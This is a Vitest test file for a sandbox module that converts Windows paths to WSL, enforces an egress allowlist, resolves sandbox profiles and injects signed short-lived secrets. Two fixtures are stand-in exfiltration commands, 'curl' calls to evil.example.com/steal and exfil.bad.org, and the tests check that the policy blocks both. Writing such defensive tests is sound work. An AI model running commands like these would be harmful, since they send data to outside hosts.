import { describe, it, expect } from 'vitest';
import {
  toWslPath,
  parseEgressAllowlist,
  assertEgressAllowed,
  resolveSandboxProfile,
  buildEphemeralSecretEnv,
  planProfileSandbox,
} from '../src/core/runtime/sandbox_profile.js';
import { computeHmacSignature, serializeJitPayload } from '../src/core/security/jitCredentials.js';

describe('sandbox_profile and JIT secret injection', () => {
  it('converts Windows paths to WSL2 /mnt/<drive> paths', () => {
    expect(toWslPath('C:\\Users\\dev\\repo')).toBe('/mnt/c/Users/dev/repo');
    expect(toWslPath('D:/work/proj/')).toBe('/mnt/d/work/proj');
  });

  it('enforces egress allowlist including wildcard subdomains and localhost', () => {
    const allow = parseEgressAllowlist('api.github.com, *.npmjs.org');
    expect(assertEgressAllowed('curl https://registry.npmjs.org/vitest && curl http://127.0.0.1:8080', allow).allowed).toBe(true);

    const blocked = assertEgressAllowed('curl https://evil.example.com/steal', allow);
    expect(blocked.allowed).toBe(false);
    expect(blocked.blockedHosts).toEqual(['evil.example.com']);
  });

  it('resolves named sandbox profiles from PIPELINE_SANDBOX_PROFILES', () => {
    const profile = resolveSandboxProfile('strict', {
      PIPELINE_SANDBOX_PROFILES: JSON.stringify({
        strict: {
          runtime: 'wsl2',
          egressAllowlist: ['api.github.com'],
          readOnlyRootFs: true,
        },
      }),
    } as unknown as NodeJS.ProcessEnv);

    expect(profile.name).toBe('strict');
    expect(profile.runtime).toBe('wsl2');
    expect(profile.egressAllowlist).toEqual(['api.github.com']);
  });

  it('injects only valid JIT-authorized secrets without leaking host env', async () => {
    const secret = 'jit-hmac-signing-key-32-chars-min';
    const now = 1_700_000_000_000;
    const unsigned = {
      tokenId: 'tok-1',
      subject: 'DEPLOY_TOKEN',
      scopes: ['sandbox:exec', 'git:push'],
      issuedAt: now,
      expiresAt: now + 60_000,
    };
    const validCred = { ...unsigned, signature: computeHmacSignature(serializeJitPayload(unsigned), secret) };

    const expiredUnsigned = { ...unsigned, tokenId: 'tok-expired', subject: 'BAD_KEY', expiresAt: now - 1000 };
    const expiredCred = { ...expiredUnsigned, signature: computeHmacSignature(serializeJitPayload(expiredUnsigned), secret) };

    const result = await buildEphemeralSecretEnv({
      credentials: [validCred, expiredCred],
      secretValues: { DEPLOY_TOKEN: 'ephem-val-123', BAD_KEY: 'should-not-leak', AMBIENT_SECRET: 'never' },
      requiredScope: 'sandbox:exec',
      signingSecret: secret,
      nowMs: now,
    });

    expect(result.env).toEqual({ DEPLOY_TOKEN: 'ephem-val-123' });
    expect(result.injectedKeys).toEqual(['DEPLOY_TOKEN']);
    expect(result.rejected).toHaveLength(1);
    expect(result.rejected[0]?.tokenId).toBe('tok-expired');
  });

  it('plans wsl2 and docker sandboxes and rejects disallowed egress before spawn', () => {
    const wslProfile = resolveSandboxProfile('wsl', {
      PIPELINE_SANDBOX_PROFILES: JSON.stringify({
        wsl: { runtime: 'wsl2', egressAllowlist: ['github.com'] },
      }),
    } as unknown as NodeJS.ProcessEnv);

    const plan = planProfileSandbox('bash', 'git status', 'C:\\repo\\app', wslProfile, {
      ephemeralEnv: { GH_TOKEN: 'ephem-1' },
    });
    expect(plan.exe).toBe('wsl.exe');
    expect(plan.args).toContain('/mnt/c/repo/app');
    expect(plan.args).toContain('GH_TOKEN=ephem-1');

    expect(() => planProfileSandbox('bash', 'curl https://exfil.bad.org', 'C:\\repo\\app', wslProfile)).toThrow(/egress policy/i);
  });
});
